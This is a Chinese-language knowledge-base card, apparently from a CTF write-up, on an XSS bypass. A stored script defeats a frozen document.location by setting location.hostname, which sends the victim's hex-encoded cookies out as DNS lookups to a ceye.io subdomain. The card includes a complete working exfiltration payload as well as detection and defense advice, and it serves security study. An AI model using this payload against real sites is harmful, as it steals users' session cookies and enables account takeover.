---
id: web-generic-xss-csp-sandbox-frozen-location-hostname-dns-exfil
title: CSP sandbox allow-scripts allow-same-origin + Object.freeze(document.location) 下的 XSS 外带：改 location.hostname 仍可触发导航，把 cookie 十六进制拼进子域名看 DNS 查询记录（ceye.io）
type: scenario
domain: web
path: web/generic/xss
technique: csp-sandbox-frozen-location-hostname-dns-exfil
tags:
- xss
- csp
- sandbox
- location
- freeze
- dns-exfil
- hostname
- ctf
- web
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1321
  verified_at: '2026-12-16T13:37:48+08:00'
  notes: 已对照原文与截图核对：CSP 头、beforeunload+Object.freeze(document.location) 预置脚本、改 location.hostname + hex cookie 子域 DNS 外带（ceye DNS 日志解码）均与原文一致；未复测。
url: /docs/web/generic/xss/web-generic-xss-csp-sandbox-frozen-location-hostname-dns-exfil/
draft: false
kb_aliases:
- jail 题解
- Object.freeze(document.location) 绕过
- location.hostname 外带
- 冻结 location 后改 hostname
- CSP sandbox XSS DNS 外带
- ceye 子域名 hex 外带
---

## 一句话结论

一道 XSS 题（可向页面写内容并把 id 提交给 admin bot 访问）：页面 CSP 为 `sandbox allow-scripts allow-same-origin; … connect-src 'none'; …`，且页面预置脚本 `window.addEventListener("beforeunload",…); Object.freeze(document.location)` 把 location 冻住——`location.href='http://attacker/?'+document.cookie` 这类跳转在 Firefox 可行、在 Chrome（bot）里却跳不了。绕过思路：虽然 `href` 改不了，但 **`location.hostname` 属性仍可赋值并触发导航**，于是 `location.hostname=stringToHex(document.cookie).substr(0,60)+".<ns>.ceye.io"` 让浏览器对被构造的域名做 DNS 查询，在 DNS 日志平台（ceye.io）读回十六进制子域名即拿到 cookie 里的 flag。

## 原理

- **题面**：可向某页面写内容（留言/发帖），把页面 id 提交给 admin bot 访问；cookie 里有两条提示 `hint1=flag1_is_in_cookie`、`hint2=meta_refresh_is_banned_in_server`；目标是打到 admin 的 cookie。
- **CSP**：`Content-Security-Policy: sandbox allow-scripts allow-same-origin; base-uri 'none'; default-src 'self'; script-src 'unsafe-inline' 'self'; connect-src 'none'; object-src 'none'; frame-src 'none'; font-src data: 'self'; style-src 'unsafe-inline' 'self';` —— 有 `unsafe-inline` 可执行内联脚本，但 `connect-src 'none'` 禁止 fetch/XHR/WebSocket 等外联；顶层导航不受 connect-src 限制（原文“跳转可以无视一切 CSP”）。
- **页面的反跳转预置脚本**：每个帖子渲染时自带 `<script>window.addEventListener("beforeunload", function (event) { event.returnValue = "Are you sure want to exit?"; return "Are you sure want to exit?"; }); Object.freeze(document.location)</script>` —— 把 `document.location` 冻结。Firefox 下 `<img src=1 onerror="location.href='http://xxxx/?'+document.cookie">` 可跳走，但 bot 是 Chrome，`location.href` 赋值不再生效。
- **绕过——改 hostname**：查看 `location` 对象（DevTools），`Object.freeze(document.location)` 冻结后对象无法解冻（只能克隆），`href` 不可改；但 `host` 与 `hostname` 属性仍可被赋值，且赋值会产生导航效果（同协议/路径，仅换主机）。由于 DNS 解析发生在导航前，把数据编码进子域名即可把信息带出去（不一定需要目标服务器响应）。
- **外带编码**：`stringToHex(document.cookie)` 把 cookie 每个字符 `charCodeAt(i).toString(16)` 拼成 hex 串，取 `.substr(0,60)`（每段 60 个 hex 字符）加 `.g3r5vi.ceye.io` 后赋给 `location.hostname` → DNS 查询记录里出现 `<hex>.g3r5vi.ceye.io`，到 ceye.io 平台看 DNS 日志、hex 解码即得 `flag=…;`。
- 结果：原文在 DNS 日志拿到 hex 串并解出 flag（原文形态为 `flag=…{welc0me_t0_the_chaos_w0r1d}; P…`，后续分段同理）。

## 触发条件

- 受害者（bot）浏览器是 Chrome，且能注入/存储并执行内联脚本（script-src 允许 unsafe-inline）。
- 页面 CSP 禁止外联（connect-src 'none'）但不禁顶层导航；页面预置脚本 `Object.freeze(document.location)` 令 `location.href` 赋值失效。
- 能观察外带目标的 DNS 查询记录（如 ceye.io 等 DNS log 平台）——只要浏览器做 DNS 解析即可，无需服务器回包。

## 利用步骤

1. 确认可写页面并提交 id 给 admin bot；抓回页面看 CSP 响应头与预置脚本（beforeunload + `Object.freeze(document.location)`）。
2. 试 Firefox payload `<img src=1 onerror="location.href='http://x/?'+document.cookie">` 确认逻辑成立但浏览器差异（Chrome 被冻住）。
3. 在 DevTools 研究被 freeze 的 `location` 对象：`href` 不可改，但 `host`/`hostname` 存在 setter 且赋值会导航。
4. 用 hex 编码 cookie 的子域名 payload 提交：
   ```html
   <script>
   function stringToHex(str){ var val=""; for(var i=0;i<str.length;i++){ val += str.charCodeAt(i).toString(16); } return val; }
   location.hostname = stringToHex(document.cookie).substr(0,60) + ".g3r5vi.ceye.io";
   </script>
   ```
5. 看 ceye.io 的 DNS query 记录，取 hex 子域解码；cookie 长时用 substr 分段再取。
6. 拼接得到 flag。

## PoC

```html
<!-- Chrome 下生效（Firefox 可直接 location.href 跳走） -->
<script>
function stringToHex(str){
    var val="";
    for(var i = 0; i < str.length; i++){ val += str.charCodeAt(i).toString(16); }
    return val;
}
location.hostname = stringToHex(document.cookie).substr(0,60) + ".g3r5vi.ceye.io";
</script>
```

预置的“反跳转”脚本（题面源码）：

```html
<script>
window.addEventListener("beforeunload", function (event) {
  event.returnValue = "Are you sure want to exit?"
  return "Are you sure want to exit?"
})
Object.freeze(document.location)
</script>
```

说明：PoC 按原文 payload 整理（ceye 子域保留原文示例）；原文在真实 bot 上打到 cookie 并解出 flag，本会话未复测。

## 变体与关联

- 关联：[[web-generic-xss-csp-navigation-location-meta-refresh-exfil]]（CSP 只限资源加载不限顶层导航 → 用 location/meta 跳转外带的通用卡）、[[web-generic-xss-csp-self-trailing-dot-hostname-fqdn-sandbox-script-block]]（hostname 相关 CSP 技巧）、[[web-generic-xss-meta-csp-dangling-markup-bypass]]。
- 变体：子域外带也可换 dnslog 平台/自建权威 DNS；可外带的数据量受单个 label 63 字符限制，长数据分段多次导航或换 `${hostname}` 拼接；同题目的后续 `password` 题也用同一 location.hostname 外带通道。
- 边界：`sandbox allow-scripts allow-same-origin` 同时出现等于未沙箱化（允许脚本 + 同源 = 可逃逸 sandbox 语义）；connect-src 未禁顶层导航是前提。

## 检测与防御

- 防御：不要用 `Object.freeze(document.location)` 当防护（可被 hostname 绕过）；CSP 加 `navigate-to 'none'`/`form-action 'none'`（浏览器支持有限）并用 `sandbox` 不含 allow-same-origin 的组合；对外带做网络层限制（企业 DNS 监控异常子域、禁止访问 ceye/dnslog 类域名）；输出点做严格 HTML 转义防存储型 XSS。
- 检测：页面 CSP 中出现 `sandbox allow-scripts allow-same-origin` 组合；访问日志/内容中出现 `<script>…location.hostname…</script>`、`charCodeAt(...).toString(16)` 等外带模式；DNS 请求中出现超长 hex 子域名。
